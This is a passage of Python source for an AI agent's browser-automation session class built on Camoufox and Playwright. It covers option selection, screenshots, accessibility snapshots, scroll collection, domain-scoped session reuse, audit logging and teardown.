        `value`, `label`, `index` — and `named`.

        Returns a status dict — `ok`, `not_a_select`, `select_disabled`,
        `multiple`, `no_such_option`, `option_disabled`, `failed` — the way
        `download` does; the tool writes the sentence. The choosing is
        Playwright's `select_option`, so the page's own `input` and `change`
        handlers fire and the wait for actionability is the one `click` and
        `fill` get; ref staleness is `_resolve_ref`'s.

        For a select the snapshot withholds, the value is still set — the
        agent may have been given a card expiry to fill — but no option's
        label, value or count of siblings comes back through here.
        """
        self._require_open()
        ref_or_selector = _as_ref_or_selector(ref_or_selector)
        url = self._page.url
        mode = "ref" if _is_ref(ref_or_selector) else "css"
        locator = self._action_locator(ref_or_selector)
        probe = locator.evaluate(_SELECT_PROBE_JS) or {}
        row = {"selector": ref_or_selector, "mode": mode, "by": by}
        tag = str(probe.get("tag") or "")
        if tag != "select":
            self._audit_action(
                "select", url, "failed",
                reason="not_a_select", tag=tag, **row,
            )
            return {
                "status": "not_a_select", "tag": tag,
                "input_type": str(probe.get("type") or ""),
            }
        secret = bool(probe.get("secret"))
        row["secret"] = secret
        option_count = int(probe.get("optionCount") or 0)
        if probe.get("disabled"):
            self._audit_action(
                "select", url, "failed", reason="select_disabled", **row,
            )
            return {"status": "select_disabled"}
        if probe.get("multiple"):
            self._audit_action(
                "select", url, "failed", reason="multiple", **row,
            )
            return {"status": "multiple"}
        # Empty for a withheld select: the page was never asked for them.
        options = list(probe.get("options") or [])
        chosen = None
        if not secret:
            chosen = _match_select_option(options, by, named)
            if chosen is None:
                self._audit_action(
                    "select", url, "failed",
                    reason="no_such_option", option_count=option_count, **row,
                )
                return {
                    "status": "no_such_option", "secret": False, "by": by,
                    "named": named, "options": options,
                    "option_count": option_count,
                }
            if chosen.get("disabled"):
                self._audit_action(
                    "select", url, "failed", reason="option_disabled", **row,
                )
                return {
                    "status": "option_disabled", "secret": False,
                    "value": chosen.get("value", ""),
                    "label": chosen.get("label", ""),
                }
        try:
            if by == "value":
                locator.select_option(value=str(named), timeout=timeout)
            elif by == "label":
                locator.select_option(label=str(named), timeout=timeout)
            else:
                locator.select_option(index=int(named), timeout=timeout)
        except Exception as exc:
            if _is_session_dead(exc):
                raise
            self._audit_action(
                "select", url, "failed", **row, **_audit_error(exc),
            )
            if secret:
                # Nothing was pre-checked here, so Playwright's own failure is
                # all there is to go on — and it says no more than that.
                return {
                    "status": "no_such_option", "secret": True, "by": by,
                    "options": [], "option_count": option_count,
                }
            return {"status": "failed", "reason": str(exc)}

        # Read before the URL is waited on: a change handler that navigates
        # takes the element with it, and then what the probe matched is the
        # last true statement about what was chosen.
        after: dict = {}
        try:
            after = locator.evaluate(_SELECT_CHOSEN_JS) or {}
        except Exception:
            after = {}
        if not secret and not after:
            after = {
                "value": (chosen or {}).get("value", ""),
                "label": (chosen or {}).get("label", ""),
            }
        navigated = self._page.url != url
        if not navigated:
            try:
                self._page.wait_for_url(
                    lambda current: current != url,
                    timeout=_SELECT_URL_SETTLE_MS,
                )
                navigated = True
            except Exception:
                navigated = False
        try:
            url_after = self._page.url
        except Exception:
            url_after = url
        if not secret:
            row["chose"] = _one_line(
                str(after.get("value") or ""), _SELECT_OPTION_LIMIT,
            )
        self._audit_action(
            "select", url, "ok",
            navigated=navigated, page_url=url_after, **row,
        )
        return {
            "status": "ok", "secret": secret,
            "value": "" if secret else str(after.get("value") or ""),
            "label": "" if secret else str(after.get("label") or ""),
            "url_before": url, "url_after": url_after, "navigated": navigated,
        }

    def screenshot(
        self, full_page: bool = False, save_to: str | None = None
    ) -> bytes | str:
        """Capture a screenshot of the current page.

        Returns PNG bytes by default. When `save_to` is given, writes
        the image to that path and returns the path string instead —
        escape hatch for large full-page screenshots that cause memory
        pressure in the agent loop. Caller owns cleanup of the saved
        file; AuthBrowser does not track or auto-remove it on close.

        Audit logs byte_size, not the image data."""
        self._require_open()
        try:
            url = self._page.url
        except AttributeError:
            url = ""
        try:
            if save_to:
                self._page.screenshot(full_page=full_page, path=save_to)
                byte_size = (
                    os.path.getsize(save_to) if os.path.exists(save_to) else 0
                )
                self._audit_action(
                    "screenshot", url, "ok",
                    full_page=full_page, byte_size=byte_size,
                    saved=save_to,
                )
                return save_to
            png = self._page.screenshot(full_page=full_page)
            self._audit_action(
                "screenshot", url, "ok",
                full_page=full_page, byte_size=len(png),
            )
            return png
        except Exception as exc:
            self._audit_action(
                "screenshot", url, "failed",
                full_page=full_page, **_audit_error(exc),
            )
            raise

    def wait_for(self, ref_or_selector: str, timeout: int = 30000) -> None:
        """Wait for an element to become visible. Accepts a `@eN` ref
        or CSS selector. A selector that matches nothing yet is waited for:
        appearing is what this call is for."""
        self._require_open()
        ref_or_selector = _as_ref_or_selector(ref_or_selector)
        url = self._page.url
        mode = "ref" if _is_ref(ref_or_selector) else "css"
        timeout = (
            _WAIT_FOR_CEILING_MS if timeout <= 0
            else min(timeout, _WAIT_FOR_CEILING_MS)
        )
        try:
            self._resolve_ref(ref_or_selector).wait_for(
                timeout=timeout, state="visible",
            )
        except Exception as exc:
            error_name = type(exc).__name__
            self._audit_action(
                "wait_for", url, "failed",
                selector=ref_or_selector, mode=mode, timeout=timeout,
                timeout_hit="timeout" in error_name.lower(),
                error=error_name,
            )
            raise
        self._audit_action(
            "wait_for", url, "ok",
            selector=ref_or_selector, mode=mode, timeout=timeout,
        )

    def extract(self) -> str:
        """Return full HTML — audit-wrapped wrapper around get_page_html."""
        self._require_open()
        url = self._page.url
        try:
            html = self.get_page_html()
        except Exception as exc:
            self._audit_action(
                "extract", url, "failed", **_audit_error(exc),
            )
            raise
        self._audit_action("extract", url, "ok", html_size=len(html))
        return html

    def switch_tab(self, index: int):
        """Switch the active page to the tab at `index` in the current
        context. The new tab persists across subsequent calls (spec
        Q2 default = persist, matches user mental model)."""
        self._require_open()
        pages = self._context.pages
        from_index = pages.index(self._page) if self._page in pages else -1
        from_url = self._page.url
        try:
            if index < 0 or index >= len(pages):
                raise IndexError(
                    f"switch_tab: index {index} out of range "
                    f"(context has {len(pages)} page(s))"
                )
            self._page = pages[index]
        except Exception as exc:
            self._audit_action(
                "switch_tab", from_url, "failed",
                from_index=from_index, to_index=index,
                **_audit_error(exc),
            )
            raise
        self._audit_action(
            "switch_tab", self._page.url, "ok",
            from_index=from_index, to_index=index,
            url_at_target=self._page.url,
        )
        return self._page

    def wait_for_popup(self, timeout: int = 30000):
        """Wait for a site-opened popup (window.open / target=_blank)
        and return the new Page. Use `switch_tab` afterwards to make
        the popup the active page."""
        self._require_open()
        return self._page.wait_for_event("popup", timeout=timeout)

    def _evaluate_through_navigation(self, what: str, call: Callable[[], Any]) -> Any:
        """Run `call` (a closure over `self._page.evaluate`); when the page
        navigates under it, wait for the document to settle and run it again,
        `_NAVIGATION_RETRIES` more times at most. Any other error propagates
        at once. Runs on the session thread, which owns the thread-affine
        `Page`; the tool's session lock still wraps the whole call. A call its
        waiter has given up on (`_call_abandoned`, as `collect` reads it) is
        neither settled nor retried: nobody reads the answer."""
        attempts = _NAVIGATION_RETRIES + 1
        last: Optional[BaseException] = None
        for attempt in range(1, attempts + 1):
            if attempt > 1 and self._call_abandoned():
                raise PageKeptNavigating(
                    f"the {what} call was abandoned after {attempt - 1} attempt(s) "
                    "lost the page to a navigation; not retried"
                ) from last
            try:
                return call()
            except Exception as exc:
                if not _is_navigation_during_evaluate(exc):
                    raise
                last = exc
                if attempt == attempts or self._call_abandoned():
                    continue  # the check above, or the loop's end, decides
                log.warning(
                    "%s hit a navigation (attempt %d of %d, url=%s): %s; "
                    "waiting for the page to settle and retrying",
                    what, attempt, attempts, getattr(self._page, "url", ""),
                    str(exc).strip().split("\n", 1)[0],
                )
                self._settle_after_navigation()
        reason = str(last).strip().split("\n", 1)[0]
        raise PageKeptNavigating(
            f"the page kept navigating: {attempts} {what} attempts each lost "
            f"the page under them ({reason}). Wait a few seconds and call it "
            "again, or use browser_screenshot to see the page as it is."
        ) from last

    def _settle_after_navigation(self) -> None:
        """Bounded wait for DOMContentLoaded plus a short beat; a timeout or
        error is swallowed, the retry that follows reports the truth."""
        try:
            self._page.wait_for_load_state(
                "domcontentloaded", timeout=_NAVIGATION_SETTLE_TIMEOUT_MS,
            )
            self._page.wait_for_timeout(_NAVIGATION_SETTLE_PAUSE_MS)
        except Exception as exc:
            log.debug("settle after navigation did not complete: %s", exc)

    def a11y_snapshot(self) -> tuple[str, dict]:
        """Build an accessibility-tree snapshot of the current page.

        Returns (tree_text, refs) where tree_text is an indented textual
        representation tagged with `@eN` ids on interactive nodes, and
        refs maps each `@eN` to a {role, name} dict. The result is
        cached on `self._last_refs` so subsequent `click`/`fill`/
        `wait_for` calls can resolve refs against the same snapshot.
        Refs are NOT stable across snapshots — a fresh call rebuilds
        the map from scratch. A page navigating mid-evaluate is waited
        out and retried (`_evaluate_through_navigation`)."""
        self._require_open()
        url = self._page.url

        def _evaluate() -> Any:
            self._snapshot_serial += 1
            return self._page.evaluate(
                _A11Y_DOM_SNAPSHOT_JS, self._snapshot_serial,
            )

        try:
            raw = self._evaluate_through_navigation("snapshot", _evaluate)
            tree_text, refs = _build_a11y_tree(raw) if raw else ("", {})
            self._last_refs = refs
        except Exception as exc:
            self._audit_action(
                "snapshot", url, "failed", **_audit_error(exc),
            )
            raise
        self._audit_action(
            "snapshot", url, "ok",
            node_count=len(refs), char_count=len(tree_text),
        )
        return tree_text, refs

    def detect_scrollable_containers(self) -> list[dict]:
        """Detect scrollable containers on the page and return CSS hints."""
        self._require_open()
        try:
            return self._page.evaluate(_DETECT_SCROLLABLE_CONTAINERS_JS) or []
        except Exception:
            return []

    def _call_abandoned(self) -> bool:
        """True when the call running on this session's thread has been given
        up on by its waiter. Long loops read it between iterations."""
        rec = getattr(self._executor, "current", None)
        return bool(rec is not None and rec.abandoned)

    def collect(
        self,
        container: str,
        item_selector: str,
        extract: list[str],
        max_scrolls: int = 30,
        scroll_pause_ms: int = 5000,
        dedup_by: str = "text",
        time_budget_s: Optional[float] = None,
    ) -> dict:
        """Scroll a container and collect all matching items.

        Scrolls the container, extracts items matching item_selector,
        deduplicates by dedup_by key, repeats until no new items appear
        or max_scrolls is reached. Returns {items: [...], total, scrolls_done}.

        Also stops, keeping what it has, when `time_budget_s` (default
        `_COLLECT_TIME_BUDGET`, below `_SESSION_CALL_TIMEOUT`) has passed or
        the caller has given up on the call (`_call_abandoned`). Checked
        between iterations; one blocking `scroll()` is not interrupted.
        """
        self._require_open()
        import time as _time
        if time_budget_s is None:
            time_budget_s = _COLLECT_TIME_BUDGET
        _deadline = _time.monotonic() + time_budget_s

        _COLLECT_ITEMS_JS = """
        ({containerSel, itemSelector, extractAttrs}) => {
          const ct = document.querySelector(containerSel);
          if (!ct) return {error: 'container not found: ' + containerSel};
          const els = document.querySelectorAll(itemSelector);
          const items = [];
          for (const el of els) {
            if (!ct.contains(el) && !el.contains(ct)) {
              const closestScroller = el.closest(containerSel);
              if (!closestScroller) continue;
            }
            const item = {};
            for (const attr of extractAttrs) {
              if (attr === 'text') {
                item.text = el.textContent.trim().replace(/\\s+/g, ' ');
              } else if (attr === 'href') {
                const a = el.tagName === 'A' ? el : el.querySelector('a');
                item.href = a ? a.href : '';
              } else if (attr === 'html') {
                item.html = el.innerHTML;
              } else {
                item[attr] = el.getAttribute(attr) || '';
              }
            }
            items.push(item);
          }
          return {items, found: els.length, matched: items.length};
        }
        """

        all_items: list[dict] = []
        seen_keys: set[str] = set()
        dupes_skipped = 0
        scrolls_done = 0
        consecutive_empty = 0
        max_consecutive_empty = 10
        url = self._page.url

        # Three ways out of this loop and they mean opposite things: the list
        # ended, the scroll budget ran out, or scrolling threw. Reporting only
        # the item count made "collected everything" and "stopped early"
        # print identically, and an agent could not tell which it had.
        stop_reason = "scroll_budget_exhausted"
        unpainted_scrolls = 0
        raf_min = None
        for _pass in range(max_scrolls + 1):
            result = self._page.evaluate(_COLLECT_ITEMS_JS, {
                "containerSel": container,
                "itemSelector": item_selector,
                "extractAttrs": extract or ["text"],
            })
            if isinstance(result, dict) and "error" in result:
                self._audit_action("collect", url, "failed", error=result["error"])
                return {"error": result["error"], "items": [], "total": 0, "scrolls_done": scrolls_done}

            new_count = 0
            for item in (result or {}).get("items", []):
                key = item.get(dedup_by, str(item))
                if key and key not in seen_keys:
                    seen_keys.add(key)
                    all_items.append(item)
                    new_count += 1
                else:
                    dupes_skipped += 1

            if new_count > 0:
                consecutive_empty = 0
            elif scrolls_done > 0:
                consecutive_empty += 1
                if consecutive_empty >= max_consecutive_empty:
                    stop_reason = "list_exhausted"
                    break

            # The last pass collects and stops: scrolling once more would move
            # the page with nothing left to read it. Without this the loop
            # scrolled `max_scrolls + 1` times and reported one more scroll
            # than the caller asked for — Ark, 2026-08-23, live on Hacker News:
            # «6 scrolls» against `max_scrolls=5`.
            if _pass == max_scrolls:
                break

            if getattr(self, "_call_abandoned", lambda: False)():
                stop_reason = "abandoned"
                break
            if _time.monotonic() >= _deadline:
                stop_reason = "time_budget"
                break

            try:
                step = self.scroll("down", 800)
            except Exception as e:
                stop_reason = f"scroll_failed: {type(e).__name__}"
                break

            scrolls_done += 1
            # scroll() reads the frame rate itself and falls back to
            # scrollBy when the window is not repainting, so the loop only
            # keeps count of it for the answer.
            if isinstance(step, dict) and step.get("starved") is True:
                unpainted_scrolls += 1
                r = step.get("raf")
                if isinstance(r, (int, float)):
                    raf_min = r if raf_min is None else min(raf_min, r)
            _time.sleep(max(0.0, min(
                scroll_pause_ms / 1000.0, _deadline - _time.monotonic(),
            )))

        self._audit_action(
            "collect", url, "ok",
            container=container, item_selector=item_selector,
            total=len(all_items), scrolls=scrolls_done,
            **({"unpainted_scrolls": unpainted_scrolls, "raf_min": raf_min}
               if unpainted_scrolls else {}),
        )
        result_dict: dict = {
            "items": all_items,
            "total": len(all_items),
            "scrolls_done": scrolls_done,
            "max_scrolls": max_scrolls,
            "stop_reason": stop_reason,
            "time_budget_s": time_budget_s,
            # How many scrolls in a row added nothing when the loop ended.
            # «The budget ran out» and «the budget ran out while the last four
            # scrolls added nothing» are different claims: the first invites
            # raising max_scrolls, the second says the page may simply have no
            # more to give. Ark, 2026-08-23, on Hacker News: 30 fixed items,
            # 150 duplicates, and advice to raise a budget that would change
            # nothing.
            "consecutive_empty": consecutive_empty,
        }
        if unpainted_scrolls:
            result_dict["unpainted_scrolls"] = unpainted_scrolls
            result_dict["raf_min"] = raf_min
        if dupes_skipped > 0:
            result_dict["warning"] = f"{dupes_skipped} duplicates skipped, consider specifying unique attribute for dedup_by"
        return result_dict

    def _check_ref_identity(self, ref: str, node: dict, locator) -> None:
        """Refuse a ref whose element is no longer the one the snapshot named.

        The mark survives a re-render that reuses the DOM node for other
        content — React does this to a button whose siblings come and go —
        so `count() > 0` says the node exists and nothing about it being the
        node the agent read. Seen 2026-09-29 on a quiz page: a banner came
        and went, `@e20` was "Skip" and then "Answer", and the click
        pressed the second. Role and accessible name are compared as the
        snapshot recorded them; a mismatch raises ValueError naming both.
        A read that fails decides nothing, as with `count()`."""
        try:
            now = locator.first.evaluate(
                _REF_IDENTITY_JS, timeout=_REF_IDENTITY_TIMEOUT_MS,
            )
        except Exception:
            return
        if not isinstance(now, dict):
            return
        was_role = node.get("role", "")
        was_name = _one_line(str(node.get("name", "") or ""), 200)
        now_role = now.get("role", "")
        now_name = _one_line(str(now.get("name", "") or ""), 200)
        if was_role == now_role and was_name == now_name:
            return
        raise ValueError(
            f"ref {ref!r} no longer points at the element the snapshot "
            f"showed: it was {was_role} \"{was_name}\", it is now "
            f"{now_role} \"{now_name}\". The page re-rendered, so nothing was "
            "done; call a11y_snapshot() (browser_snapshot) for fresh refs "
            "and act on those"
        )

    def _resolve_ref(self, ref_or_selector: str):
        """Map a `@eN` ref against the last snapshot to a Playwright
        locator; fall back to treating the string as a CSS selector.

        The ref addresses the exact element the snapshot walked, via the
        `data-dpc-el` mark stamped during that walk. Addressing it by
        (role, name) instead — what this did before — fails on real
        pages in two ways, both seen in one session against YouTube
        Studio and TikTok:

        * an element with no accessible name (every icon button) produced
          `get_by_role("button")`, which matched all 24 buttons on the
          page and died instantly on strict mode;
        * a name that does exist is rarely unique, and the ordinal used to
          disambiguate it assumed the page had not re-rendered between
          the snapshot and the click — on a Polymer app it usually has.

        Raises ValueError for a ref missing from `_last_refs`, and for one
        whose element is no longer in the page, so the caller can tell the
        agent to take a fresh snapshot instead of waiting out a timeout on
        a locator that can never match."""
        self._require_open()
        ref_or_selector = _as_ref_or_selector(ref_or_selector)
        if _is_ref(ref_or_selector):
            node = self._last_refs.get(ref_or_selector)
            if node is None:
                raise ValueError(
                    f"unknown ref {ref_or_selector!r} — "
                    "call a11y_snapshot() to refresh"
                )
            el_id = node.get("el", "")
            if not el_id:
                raise ValueError(
                    f"ref {ref_or_selector!r} carries no element mark — "
                    "call a11y_snapshot() to refresh"
                )
            locator = self._page.locator(f'[data-dpc-el="{el_id}"]')
            # count() answers now; letting a vanished element go to click()
            # costs the full timeout and then reports it as if the element
            # were merely slow. A count() that itself fails decides nothing —
            # fall through and let the action speak.
            try:
                present = locator.count()
            except Exception:
                present = -1
            if present == 0:
                raise ValueError(
                    f"ref {ref_or_selector!r} is stale — the page changed "
                    "since the snapshot; call a11y_snapshot() to refresh"
                )
            if present > 0:
                self._check_ref_identity(ref_or_selector, node, locator)
            return locator
        return self._page.locator(ref_or_selector)

    def _action_locator(self, ref_or_selector: str):
        """`_resolve_ref` for a click, fill or select. A CSS selector that matches
        nothing gets `_ABSENT_SELECTOR_GRACE_MS` to appear and is then refused with
        a ValueError, rather than waiting out the action's whole timeout for an
        error that does not say the selector is wrong. A count that fails decides
        nothing; the action speaks."""
        locator = self._resolve_ref(ref_or_selector)
        if _is_ref(_as_ref_or_selector(ref_or_selector)):
            return locator
        try:
            present = locator.count()
        except Exception:
            return locator
        if present:
            return locator
        try:
            locator.first.wait_for(state="attached", timeout=_ABSENT_SELECTOR_GRACE_MS)
        except Exception as exc:
            if not _is_timeout(exc):
                raise
            raise ValueError(
                f"selector {ref_or_selector!r} matches nothing on this page "
                f"(waited {_ABSENT_SELECTOR_GRACE_MS // 1000}s) — call "
                "browser_snapshot() and use its @eN ref"
            ) from None
        return locator

    def close(self) -> None:
        """Release browser resources. Safe to call multiple times.

        Idempotent + race-tolerant: the live-only work (audit + cookie
        writeback) is guarded by `_disconnected` so a disconnect event
        firing mid-close skips the doomed IPC (the failure mode behind the
        S155 Ctrl+C hang). The Camoufox `__exit__` (driver-subprocess
        teardown) runs unconditionally in the finally block — even after a
        disconnect — so the subprocess and its OS pipe are always released;
        skipping it orphaned the pipe and left a Windows IOCP overlapped
        read pending → ProactorEventLoop spin at shutdown. This call can
        itself hang forever — Playwright's `__exit__` parks in its dispatcher
        fiber and does not return even after the subprocess is killed
        (observed 2026-08-12 17:32) — which is why the thread it runs on is a
        daemon `_PinnedThread` rather than a pool worker the interpreter
        joins. Registry / lock / thread teardown always runs too."""
        # Outside the `_disconnected` guard: the coalesced gate counts are
        # file writes that owe nothing to a live browser, and a window the
        # person closed is exactly when they must still land.
        try:
            self._flush_gate_audit()
        except Exception as exc:
            log.warning("gate audit flush failed for agent=%s: %s", self._agent_id, exc)
        try:
            if not self._disconnected:
                url = ""
                if self._page is not None:
                    try:
                        url = self._page.url
                    except Exception:
                        pass
                self._audit_action(
                    "close", url, "ok",
                    unclaimed_downloads=self._unclaimed_downloads,
                )
                if self._unclaimed_downloads:
                    log.info(
                        "session kept %d unclaimed download(s) in %s (agent=%s)",
                        self._unclaimed_downloads,
                        _unclaimed_download_dir(self._agent_id),
                        self._agent_id,
                    )
                if self._context is not None:
                    try:
                        self._persist_session_cookies()
                    except Exception as exc:
                        log.warning(
                            "cookie writeback during close failed for agent=%s: %s",
                            self._agent_id, exc,
                        )
        finally:
            # Tear down the Camoufox context manager regardless of
            # `_disconnected` — this is what kills the driver subprocess and
            # drains its pipe. Best-effort: log at DEBUG since a disconnected
            # browser's __exit__ commonly raises (connection already gone).
            if self._cm is not None:
                if not self._disconnected:
                    # A browser that went by itself was not stopped: its end is read, not announced.
                    self._note_browser_closed()
                try:
                    self._cm.__exit__(None, None, None)
                except Exception as exc:
                    log.debug(
                        "Camoufox __exit__ during close (agent=%s): %s",
                        self._agent_id, exc,
                    )
                self._end_browser_entries()
            self._cm = None
            self._browser = None
            self._context = None
            self._page = None
            _active_camoufox_browsers.discard(self)
            self._deregister()
            self._shutdown_executor()

    def _deregister(self) -> None:
        """Drop this instance from the per-agent registries — but only the
        entries that point at *this* object. An agent can hold more than one
        AuthBrowser at a time (interactive session + the browse_page fetch
        browser), and both carry the same `agent_id`; popping by id alone
        made whichever closed first evict the other's registration while
        that browser was still running."""
        if _active_browser_sessions.get(self._agent_id) is self:
            _active_browser_sessions.pop(self._agent_id, None)
            _session_locks.pop(self._agent_id, None)
        if _fetch_sessions.get(self._agent_id) is self:
            _fetch_sessions.pop(self._agent_id, None)

    def window_is_gone(self) -> bool:
        """True when this session no longer has a window behind it.

        Asked, not subscribed to. The sync Playwright client dispatches
        events only while its thread is inside a call, and a session whose
        agent has finished parks on its queue — so the `disconnected`
        listener attached at open never gets a chance to fire. Measured
        2026-08-13: a window closed by hand left seven Camoufox processes
        and 620 MB alive for as long as it was watched, with not one line
        in the log. The round trip here doubles as the flush that lets any
        pending event through.

        Only the browser-is-gone markers count. A timeout or a failed
        navigation leaves a perfectly usable window, and answering that by
        tearing the browser down would take the page out from under the
        person sitting in front of it."""
        if self._disconnected:
            return True
        page = self._page
        if page is None:
            return True
        try:
            page.title()
            return False
        except Exception as exc:
            return _is_session_dead(exc)

    def _on_browser_disconnected(self, *args: Any) -> None:
        """Fired by Playwright when the browser process detaches."""
        if self._disconnected:
            return
        self._disconnected = True
        log.info(
            "Camoufox browser disconnected (agent=%s) — releasing it",
            self._agent_id,
        )
        _active_camoufox_browsers.discard(self)
        self._deregister()
        # Hand the teardown to this session's own thread rather than just
        # dropping the handles: without `close()` the Camoufox context
        # manager never exits, so the driver subprocess and its pipe
        # outlive the browser and nothing can reach them afterwards — the
        # registries this method just emptied were the only way in.
        # Queued rather than called here, because this runs inside
        # Playwright's event dispatch and the teardown talks to the same
        # connection. `close()` shuts the thread down when it is done.
        executor = self._executor
        if executor is not None:
            try:
                executor.submit(self.close)
                return
            except Exception as exc:
                log.debug(
                    "could not queue close for agent=%s: %s", self._agent_id, exc
                )
        self._shutdown_executor()


def _requested_scope(domains: list[str] | None) -> frozenset[str] | None:
    """The scope a session built from `domains` would enforce.

    `None` for the unscoped session, which enforces nothing and carries no
    identity; a set of eTLD+1s otherwise. `None` and `frozenset()` are
    different answers — the second is a scope that was asked for and
    resolved to nothing, and it denies everything."""
    from dpc_client_core import web_auth

    if not domains:
        return None
    return frozenset(
        e for e in (web_auth.resolve_etld1(d) for d in domains) if e is not None
    )


def _session_scope_matches(session: "AuthBrowser", domains: list[str] | None) -> bool:
    """Whether a live session may serve a call asking for `domains`.

    Equality, not containment, in either direction: a wider live session
    answers a narrower request with reachability nobody asked for, and a
    narrower one spends an identity the caller did not ask for."""
    live = None if session._open_scope else frozenset(session._etld1s)
    return live == _requested_scope(domains)


def _get_or_create_session(
    agent_id: str, domains: list[str], headed: bool
) -> AuthBrowser:
    """Return an existing AuthBrowser for this agent or create one.

    Ark's D2 duplicate-open guard: a second `browser_*` tool call on
    the same agent reuses the live session instead of opening a second
    Camoufox subprocess. `headed` applies only when a NEW session is
    created; `domains` does not — a live session whose scope differs is
    closed and replaced, because reuse that ignored the argument is how an
    unscoped browser came to serve an authenticated call.

    Sync entry point — caller MUST be already running in the session's
    own thread (or this is the first call and the new session's
    executor is fresh). Async callers should use
    `_get_or_create_session_async` instead."""
    existing = _active_browser_sessions.get(agent_id)
    if existing is not None and existing._page is not None:
        try:
            if existing._page.is_closed():
                log.info("Stale session for %s (page closed) — recreating", agent_id)
                _active_browser_sessions.pop(agent_id, None)
            elif not _session_scope_matches(existing, domains):
                log.info(
                    "Session for %s is scoped to %s, call asks for %s — "
                    "replacing it rather than serving the wrong scope",
                    agent_id, sorted(existing._etld1s), domains,
                )
                try:
                    existing.close()
                except Exception as exc:
                    log.warning("closing mis-scoped session for %s: %s", agent_id, exc)
                _active_browser_sessions.pop(agent_id, None)
            else:
                return existing
        except Exception:
            log.info("Stale session for %s (check failed) — recreating", agent_id)
            _active_browser_sessions.pop(agent_id, None)
    session = AuthBrowser(agent_id=agent_id, domains=domains, headed=headed)
    session.start()
    _active_browser_sessions[agent_id] = session
    return session


IDLE_TIMEOUT_SECONDS = 30 * 60

# How often to ask a headed session whether its window is still there.
# The person who closed it should not wait minutes for the processes to
# follow, and the question costs one round trip to a browser that is
# already running.
WINDOW_PROBE_INTERVAL_SECONDS = 30

# One idle sweep per this many probe ticks — keeps the original five
# minutes without a second loop.
IDLE_SWEEP_EVERY_N_PROBES = 10

# The probe waits far less than an ordinary call. Sessions are asked one
# after another, so a single wedged browser would otherwise hold the whole
# tick for the two minutes an agent's own call is allowed — and every
# other window would go unnoticed for that long. A browser that cannot
# answer in ten seconds is not the case this sweep is looking for.
WINDOW_PROBE_TIMEOUT_SECONDS = 10

# How long the Kill waits for a session's orderly close (which writes the
# cookies back) before it kills the browser's processes instead. The same
# bound the backend's stop gives each browser.
KILL_CLOSE_TIMEOUT_SECONDS = 5


_SESSION_CALL_TIMEOUT = 120  # seconds — prevents hung executor from blocking the event loop forever

# The time a collect may spend scrolling before it hands back what it has.
# Shorter than _SESSION_CALL_TIMEOUT (120 s) and than browser_collect's own
# harness timeout (120 s), so the loop ends itself and its answer still
# arrives. The shorter tools (60 s harness timeout for scroll etc.) are given
# up on by the harness first, the inner 120 s wait_for is the backstop.
_COLLECT_TIME_BUDGET = 90.0

_call_ids = itertools.count(1)
_LATE_RESULTS_KEPT = 3


class SessionBusyError(TimeoutError):
    """The session thread is occupied by an earlier call, so this call was
    not executed (or did not get to run in time). A TimeoutError subclass so
    callers that catch the timeout keep working."""


class SessionCallAbandoned(TimeoutError):
    """This call outlived its waiter. It keeps running on the session thread
    and its result will be kept."""


def _tool_label(method_name: str) -> str:
    return "browser_snapshot" if method_name == "a11y_snapshot" else f"browser_{method_name}"


class _CallRecord:
    """One call on the pinned thread: who, when, and whether anyone still waits."""

    def __init__(self, name: str) -> None:
        self.id = next(_call_ids)
        self.name = _tool_label(name)
        self.created = time.time()
        self.started: Optional[float] = None  # wall clock; None = still queued
        self.abandoned = False
        self.done = False
        self.lock = threading.Lock()


def _hms(ts: float) -> str:
    return time.strftime("%H:%M:%S", time.localtime(ts))


def _busy_message(cur: "_CallRecord") -> str:
    since = cur.started or cur.created
    return (
        f"browser session busy: {cur.name} started {_hms(since)} "
        f"({int(time.time() - since)}s ago) is still running; "
        "this call was not executed"
    )


def _summarise_late(result: Any) -> str:
    if isinstance(result, dict) and "total" in result:
        return (
            f"{result.get('total', 0)} items after "
            f"{result.get('scrolls_done', 0)} scrolls"
        )
    text = repr(result)
    return text if len(text) <= 120 else text[:117] + "..."


def _set_current(executor: Any, rec: Optional["_CallRecord"]) -> None:
    try:
        executor.current = rec
    except AttributeError:
        pass  # a stand-in executor without the slot: nothing to track


async def _run_in_session(
    session: "AuthBrowser", method_name: str, *args: Any,
    _touch: bool = True, _timeout: float = _SESSION_CALL_TIMEOUT,
    **kwargs: Any,
) -> Any:
    """Invoke a sync AuthBrowser method on the session's dedicated
    single-worker thread. Required because Playwright sync API objects
    (Page, Context, Browser) are thread-affine; every call must come
    from the thread that owns the connection.

    `_touch=False` for calls the housekeeping makes on its own behalf:
    the window probe runs every half minute, and counting it as use would
    keep the idle timer permanently reset — a session nobody had touched
    for hours would look busy because we kept asking whether it was.

    A running call cannot be cancelled, so a waiter that gives up leaves the
    thread occupied. Three consequences are handled here: the abandoned call
    is flagged (`_CallRecord.abandoned`, which long loops read between
    iterations); a later call finding the thread held by an abandoned call
    fails at once with `SessionBusyError` naming it, instead of queueing for
    two minutes; and an abandoned call's result is kept in
    `session._late_results` for the next browser tool answer."""
    if _touch:
        session._last_activity = time.monotonic()
    loop = asyncio.get_running_loop()
    method = getattr(session, method_name)
    executor = session._get_executor()
    cur = getattr(executor, "current", None)
    if cur is not None and cur.abandoned and not cur.done:
        raise SessionBusyError(_busy_message(cur))

    rec = _CallRecord(method_name)

    def _call() -> Any:
        rec.started = time.time()
        _set_current(executor, rec)
        try:
            result = method(*args, **kwargs)
        except BaseException:
            with rec.lock:
                rec.done = True
            raise
        else:
            with rec.lock:
                rec.done = True
                late = rec.abandoned
            if late and hasattr(session, "_keep_late_result"):
                session._keep_late_result(rec, result)
            return result
        finally:
            _set_current(executor, None)

    try:
        return await asyncio.wait_for(
            loop.run_in_executor(executor, _call), timeout=_timeout,
        )
    except asyncio.TimeoutError:
        with rec.lock:
            running = rec.started is not None and not rec.done
            if running:
                rec.abandoned = True
        if running:
            raise SessionCallAbandoned(
                f"{rec.name} (call {rec.id}) did not finish within {_timeout:g}s; "
                "it is still running in the window and its result will be "
                "reported by the next browser call"
            ) from None
        cur = getattr(executor, "current", None)
        if cur is not None and cur is not rec and not cur.done:
            raise SessionBusyError(_busy_message(cur)) from None
        raise


def _reports_late_results(handler):
    """Decorator for the `browser_*` tool handlers: if a call that outlived
    its waiter has since finished, say so ahead of this tool's own answer."""
    @functools.wraps(handler)
    async def wrapper(ctx, *args, **kwargs):
        answer = await handler(ctx, *args, **kwargs)
        try:
            session = _active_browser_sessions.get(ctx.agent_root.name)
            # A late result belongs to the turn that started it, which may have been the
            # owner's in his own chat: it is not told in a room with another person's node
            # while the window is logged in as the owner (Anti #127); it waits there.
            if session is not None and _room_login_refusal(ctx, "late result", session):
                notice = ""
            else:
                notice = session._take_late_notice() if session is not None else ""
